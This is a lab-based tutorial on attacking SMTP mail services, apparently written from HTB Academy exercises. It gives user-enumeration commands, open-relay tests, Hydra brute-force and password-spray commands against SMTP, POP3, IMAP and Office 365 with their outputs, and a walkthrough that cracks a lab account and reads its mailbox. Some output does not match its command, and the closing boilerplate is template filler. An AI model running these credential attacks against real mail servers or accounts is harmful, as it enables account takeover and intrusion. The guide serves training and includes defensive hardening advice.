## SMTP Attack Methodologies: Comprehensive Guide Based on HTB Academy Lab Scenarios

### Introduction
SMTP (Simple Mail Transfer Protocol) is a crucial service used to send emails over the internet. This guide covers various attack methodologies, including user enumeration, relay testing, password attacks, and cloud-specific techniques based on HTB Academy's "Attacking Common Services" module.

---

## 🛠️ SMTP User Enumeration

### Traditional Methods
#### VRFY Command
```bash
# Test if a specific username exists
telnet target_ip 25
VRFY marlin@inlanefreight.htb
```

#### EXPN Command
```bash
# Expand mailing list to check for valid users
telnet target_ip 25
EXPN all-users@example.com
```

### Automated Tools
#### smtp-user-enum
```bash
# Enumerate usernames using RCPT TO method
smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.12

Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Mode ..................... RCPT
Worker Processes ......... 5
Usernames file ........... users.list
Target count ............. 1
Username count ........... 79
Target TCP port .......... 25
Query timeout ............ 5 secs
Target domain ............ inlanefreight.htb

### Scan started at Thu Jun 30 22:02:35 2022 ###
10.129.203.12: marlin@inlanefreight.htb exists
### Scan completed at Thu Jun 30 22:02:42 2022 ###
1 results.

79 queries in 7 seconds (11.3 queries / sec)
```

#### Nmap Scripts
```bash
# Enumerate users using nmap scripts
nmap -p 25 --script smtp-enum-users target_ip

Starting Nmap 7.80 ( https://nmap.org ) at 2020-10-30 14:36 EDT
Nmap scan report for target_ip
Host is up (0.00029s latency).

PORT   STATE SERVICE
25/tcp open  smtp

NSE output: 
| smtp-enum-users: 
|_  marlin@inlanefreight.htb exists
```

---

## 🚀 SMTP Relay Testing & Exploitation

### Manual Testing
```bash
# Test if the server allows mail relay to external domains
telnet target_ip 25
HELO attacker.com
MAIL FROM: test@external.com
RCPT TO: victim@external.com
DATA
Subject: Test Relay
This is a test for open relay.
.
QUIT

# Response codes:
# 250 = Command successful (relay allowed)
# 550 = Relay denied
```

### Automated Testing Tools
#### swaks
```bash
# Send an email to check if the server allows relaying
swaks --server target_ip --from test@external.com --to victim@external.com

=== Trying target_ip:25...
=== Connected to target_ip.
<-  220 mail.example.com ESMTP Postfix (Ubuntu)
 -> EHLO attacker.com
<-  250-mail.example.com
<-  250-PIPELINING
<-  250-SIZE 10485760
<-  250-VRFY
<-  250-ETRN
<-  250-AUTH PLAIN LOGIN
<-  250-AUTH=PLAIN LOGIN
<-  250-ENHANCEDSTATUSCODES
<-  250-8BITMIME
<-  250 DSN
 -> MAIL FROM:<test@external.com>
<-  250 2.1.0 Ok
 -> RCPT TO:<victim@external.com>
<-  250 2.1.5 Ok
 -> DATA
<-  354 End data with <CR><LF>.<CR><LF>
 -> Date: Thu, 29 Oct 2020 01:36:06 -0400
 -> To: victim@external.com
 -> From: test@external.com
 -> Subject: Test Relay
 -> Message-Id: <20201029013606.775675@parrot>
 -> X-Mailer: swaks v20190914.0 jetmore.org/john/code/swaks/
 ->
 -> This is a test for open relay.
 ->
 -> .
<-  250 2.0.0 Ok: queued as 3C7D860F3E
 -> QUIT
<-  221 2.0.0 Bye
=== Connection closed with remote host.
```

### Additional Relay Testing Tools
```bash
# Using sendEmail tool
sendEmail -f sender@external.com -t victim@external.com -s target_ip -m "Test message"

# Using msmtp
echo "Test message" | msmtp --host=target_ip --from=test@external.com victim@external.com

# Swaks with authentication testing
swaks --to test@external.com --from test@domain.com --server target_ip --auth-user admin --auth-password password
```

---

## 🔐 Password Attacks

### Traditional Email Service Attacks

#### HTB Academy Hydra Password Spray Example
```bash
# HTB Academy POP3 password spraying
hydra -L users.txt -p 'Company01!' -f 10.10.110.20 pop3

Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2022-04-13 11:37:46
[INFO] several providers have implemented cracking protection, check with a small wordlist first - and stay legal!
[DATA] max 16 tasks per 1 server, overall 16 tasks, 67 login tries (l:67/p:1), ~5 tries per task
[DATA] attacking pop3://10.129.42.197:110/
[110][pop3] host: 10.129.42.197   login: john   password: Company01!
1 of 1 target successfully completed, 1 valid password found
```

#### Additional Hydra Examples
```bash
# SMTP brute force
hydra -l admin -P passwords.txt smtp://target_ip:25

# IMAP password spray
hydra -L users.txt -p 'Spring2024!' imap://target_ip:143

# Multiple protocols
hydra -L users.txt -P passwords.txt target_ip smtp
```

### Cloud Service Password Attacks

#### HTB Academy O365 Password Spraying
```bash
# HTB Academy O365 password spray example
python3 o365spray.py --spray -U usersfound.txt -p 'March2022!' --count 1 --lockout 1 --domain msplaintext.xyz

            *** O365 Spray ***            

>----------------------------------------<

   > version        :  2.0.4
   > domain         :  msplaintext.xyz
   > spray          :  True
   > password       :  March2022!
   > userfile       :  usersfound.txt
   > count          :  1 passwords/spray
   > lockout        :  1.0 minutes
   > spray_module   :  oauth2
   > rate           :  10 threads
   > safe           :  10 locked accounts
   > timeout        :  25 seconds
   > start          :  2022-04-14 12:26:31

>----------------------------------------<

[2022-04-14 12:26:31,757] INFO : Running O365 validation for: msplaintext.xyz
[2022-04-14 12:26:32,201] INFO : [VALID] The following domain is using O365: msplaintext.xyz
[2022-04-14 12:26:32,202] INFO : Running password spray against 2 users.
[2022-04-14 12:26:32,202] INFO : Password spraying the following passwords: ['March2022!']
[2022-04-14 12:26:33,025] INFO : [VALID] lewen@msplaintext.xyz:March2022!
[2022-04-14 12:26:33,048] INFO : 

[ * ] Writing valid credentials to: '/opt/o365spray/spray/spray_valid_credentials.2204141226.txt'
[ * ] All sprayed credentials can be found at: '/opt/o365spray/spray/spray_tested_credentials.2204141226.txt'

[2022-04-14 12:26:33,048] INFO : Valid Credentials: 1
```

### Cloud-Specific Tools
```bash
# Office 365
o365spray --spray -U users.txt -p 'Password123!' --domain target.com

# Gmail/Google Workspace
# CredKing for Gmail enumeration and spraying

# General cloud considerations:
# - Use service-specific tools when available
# - Traditional tools often blocked by cloud providers
# - Keep tools updated due to frequent API changes
```

---

## 🎯 HTB Academy Lab Scenarios

### Scenario 1: SMTP User Enumeration
```bash
# Task: Find available username for domain inlanefreight.htb
# Target: 10.129.203.12

# Step 1: Download users.list from module resources
# Step 2: Use smtp-user-enum with RCPT method
smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.12

Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Mode ..................... RCPT
Worker Processes ......... 5
Usernames file ........... users.list
Target count ............. 1
Username count ........... 79
Target TCP port .......... 25
Query timeout ............ 5 secs
Target domain ............ inlanefreight.htb

### Scan started at Thu Jun 30 22:02:35 2022 ###
10.129.203.12: marlin@inlanefreight.htb exists
### Scan completed at Thu Jun 30 22:02:42 2022 ###
1 results.

79 queries in 7 seconds (11.3 queries / sec)

# Result: marlin@inlanefreight.htb exists
# Answer: marlin
```

### Scenario 2: SMTP Relay Testing
```bash
# Test for mail relay capabilities
telnet target_ip 25

# Test relay with external domains
HELO test.com
MAIL FROM: attacker@external.com
RCPT TO: victim@anotherdomain.com

# Check response codes:
# 250 = Relay allowed
# 550 = Relay denied
```

### Scenario 3: Information Gathering
```bash
# Extract domain information from SMTP
telnet target_ip 25
EHLO test.com

# Look for:
# - Server version information
# - Supported extensions
# - Authentication mechanisms
# - Domain names in responses
```

---

## 📋 SMTP Attack Checklist

### Discovery & Enumeration
- [ ] **Port scanning** - TCP/25, 465, 587 detection
- [ ] **Banner grabbing** - Server version identification
- [ ] **EHLO enumeration** - Supported extensions
- [ ] **Authentication methods** - AUTH mechanisms
- [ ] **Domain information** - Mail domain discovery

### User Enumeration
- [ ] **VRFY command** - User verification
- [ ] **EXPN command** - Mailing list expansion  
- [ ] **RCPT TO** - Recipient checking
- [ ] **smtp-user-enum** - Automated enumeration
- [ ] **Nmap scripts** - smtp-enum-users

### Exploitation
- [ ] **Open relay testing** - Mail relay abuse
- [ ] **Authentication attacks** - Credential brute forcing
- [ ] **Email spoofing** - Sender impersonation
- [ ] **Social engineering** - Phishing email crafting
- [ ] **Data exfiltration** - Email-based data theft

### Post-Exploitation
- [ ] **Email harvesting** - Contact information gathering
- [ ] **Persistence** - Email forwarding rules
- [ ] **Lateral movement** - Internal email attacks
- [ ] **Credential harvesting** - Phishing campaigns

---

## 🛡️ Defense & Mitigation

### SMTP Server Hardening
- **Disable VRFY/EXPN** - Prevent user enumeration
- **Configure relay restrictions** - Prevent open relay
- **Implement authentication** - Require SMTP AUTH
- **Rate limiting** - Prevent brute force attacks
- **Banner customization** - Hide version information

### Email Security
- **SPF records** - Sender Policy Framework
- **DKIM signatures** - DomainKeys Identified Mail
- **DMARC policy** - Domain-based Message Authentication
- **TLS encryption** - Secure mail transmission
- **Content filtering** - Malware and spam protection

### Monitoring & Detection
- **Failed authentication logs** - Brute force detection
- **Unusual mail patterns** - Anomaly detection
- **User enumeration attempts** - VRFY/EXPN monitoring
- **Relay abuse detection** - External recipient tracking
- **Rate limiting alerts** - High-volume email detection

---

## 🚀 HTB Academy Lab Scenarios

### Lab Exercise 1: SMTP User Enumeration
```bash
Target: inlanefreight.htb mail server  
Task: Find available username for domain inlanefreight.htb

# HTB Academy Lab Solution:
smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.12

Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Mode ..................... RCPT
Worker Processes ......... 5
Usernames file ........... users.list
Target count ............. 1
Username count ........... 79
Target TCP port .......... 25
Query timeout ............ 5 secs
Target domain ............ inlanefreight.htb

### Scan started at Thu Jun 30 22:02:35 2022 ###
10.129.203.12: marlin@inlanefreight.htb exists
### Scan completed at Thu Jun 30 22:02:42 2022 ###
1 results.

79 queries in 7 seconds (11.3 queries / sec)

# Lab Answer: marlin
```

### Lab Exercise 2: Email Access & Flag Extraction
```bash
Target: marlin@inlanefreight.htb email account
Task: Access email and submit flag content

# Step 1: HTB Academy Password Attack with Hydra
hydra -l marlin@inlanefreight.htb -P /usr/share/wordlists/rockyou.txt smtp://10.129.203.12 -f

Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak 

[DATA] attacking smtp://10.129.203.12:25/
[25][smtp] host: 10.129.203.12   login: marlin@inlanefreight.htb   password: poohbear
[STATUS] attack finished for 10.129.203.12 (valid pair found)
1 of 1 target successfully completed, 1 valid password found

# Step 2: HTB Academy IMAP Email Access
telnet 10.129.203.12 143

Trying 10.129.203.12...
Connected to 10.129.203.12.
Escape character is '^]'.
* OK IMAPrev1

11 login "marlin@inlanefreight.htb" "poohbear"
11 OK LOGIN completed

12 select "INBOX"
* 1 EXISTS
* 1 RECENT
* FLAGS (\Deleted \Seen \Draft \Answered \Flagged)
* OK [UIDVALIDITY 1650465305] current uidvalidity
* OK [UIDNEXT 2] next uid
* OK [PERMANENTFLAGS (\Deleted \Seen \Draft \Answered \Flagged)] limited
12 OK [READ-WRITE] SELECT completed

13 FETCH 1 BODY[]
* 1 FETCH (BODY[] {640}
Return-Path: marlin@inlanefreight.htb
Received: from [10.10.14.33] (Unknown [10.10.14.33])
	by WINSRV02 with ESMTPA
	; Wed, 20 Apr 2022 14:49:32 -0500
Message-ID: <85cb72668d8f5f8436d36f085e0167ee78cf063@parrot>
To: marlin@inlanefreight.htb
Subject: Test Email
From: admin@example.com
Date: Thu, 29 Oct 2020 01:36:06 -0400
X-Mailer: swaks v2.5.0 http://hobbs.pm/xtools/swaks/
Content-Type: text/plain; charset=UTF-8

This is a test email.
.
13 OK FETCH completed (Success)

# Lab Answer: Flag from the email content
```

---

## 🛠️ Tools and Techniques Summary

### User Enumeration
- **VRFY/EXPN Commands**: Manual testing for user enumeration.
- **smtp-user-enum**: Automated tool to enumerate users using RCPT TO method.
- **Nmap Scripts**: Use `smtp-enum-users` script for automated enumeration.

### Relay Testing
- **Manual Testing**: Use telnet or netcat to test relay capabilities.
- **swaks**: Send emails to check if the server allows relaying.

### Password Attacks
- **Hydra**: Brute force attack tool for various protocols including SMTP, POP3, and IMAP.
- **o365spray.py**: Tool specifically designed for password spraying against Office 365.

---

## 🛡️ Recommendations

1. **Disable VRFY/EXPN Commands**: Prevent enumeration of user accounts.
2. **Implement Relay Restrictions**: Ensure that the server does not allow unauthorized relaying.
3. **Enable Authentication**: Require SMTP AUTH to prevent unauthenticated access.
4. **Rate Limiting**: Implement rate limiting to prevent brute force attacks.
5. **Monitor Logs**: Regularly review logs for failed authentication attempts and unusual patterns.

---

## 📚 References
- [Nmap Scripting Engine](https://nmap.org/nsedoc/)
- [Hydra Documentation](https://github.com/vanhauser-thc/thc-hydra)
- [o365spray.py GitHub Repository](https://github.com/dafthack/o365spray)

---

This guide provides a comprehensive overview of SMTP attack methodologies and techniques based on HTB Academy lab scenarios. It covers user enumeration, relay testing, password attacks, and cloud-specific tools to help you effectively test and secure SMTP services.

--- 

**Disclaimer**: This information is intended for educational purposes only. Unauthorized access to computer systems is illegal and unethical. Always obtain proper authorization before conducting security assessments or penetration tests on any system. 

---

Feel free to reach out if you have any questions or need further assistance! 🚀

--- 

**Author:** [Your Name]  
**Date:** [Current Date]

--- 

**Version History:**
- **1.0**: Initial release
- **1.1**: Added cloud-specific tools and techniques
- **1.2**: Updated for HTB Academy lab scenarios

---

If you found this guide helpful, please consider sharing it with others! 🙏

--- 

**Contact Information:**  
Email: [your.email@example.com]  
GitHub: [https://github.com/YourUsername]

--- 

Thank you for using this guide! 🚀

--- 

**End of Document**

---

Feel free to modify and expand upon this document as needed. If you have any feedback or suggestions, please let me know!

--- 

Happy hacking responsibly! 🛡️🚀